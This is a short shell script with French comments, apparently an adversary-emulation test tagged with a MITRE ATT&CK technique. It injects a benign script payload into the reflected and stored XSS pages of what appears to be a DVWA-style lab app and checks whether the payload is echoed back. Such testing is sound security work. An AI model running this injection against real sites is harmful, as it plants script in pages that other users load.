#!/bin/sh
# MITRE ATT&CK: T1059.007 - Command and Scripting Interpreter: JavaScript
TARGET="${TARGET:-proxy}"
COOKIE="${COOKIE:?Fournir un cookie de session valide (ex: COOKIE='security=low; PHPSESSID=...')}"
PAYLOAD='<script>document.title="XSS-TEST-OK"</script>'

echo "[*] XSS reflected sur http://$TARGET/vulnerabilities/xss_r/"
curl -s -b "$COOKIE" -G "http://$TARGET/vulnerabilities/xss_r/" \
  --data-urlencode "name=$PAYLOAD" -o /tmp/xss_r.html
grep -q "XSS-TEST-OK" /tmp/xss_r.html && echo "[+] Payload reflété dans la page" || echo "[-] Payload non trouvé"

echo "[*] XSS stored sur http://$TARGET/vulnerabilities/xss_s/"
curl -s -b "$COOKIE" -X POST "http://$TARGET/vulnerabilities/xss_s/" \
  --data-urlencode "txtName=attacker" \
  --data-urlencode "mtxMessage=$PAYLOAD" \
  --data-urlencode "btnSign=Sign Guestbook" -o /tmp/xss_s.html
grep -q "XSS-TEST-OK" /tmp/xss_s.html && echo "[+] Payload stocké et affiché" || echo "[-] Payload non trouvé"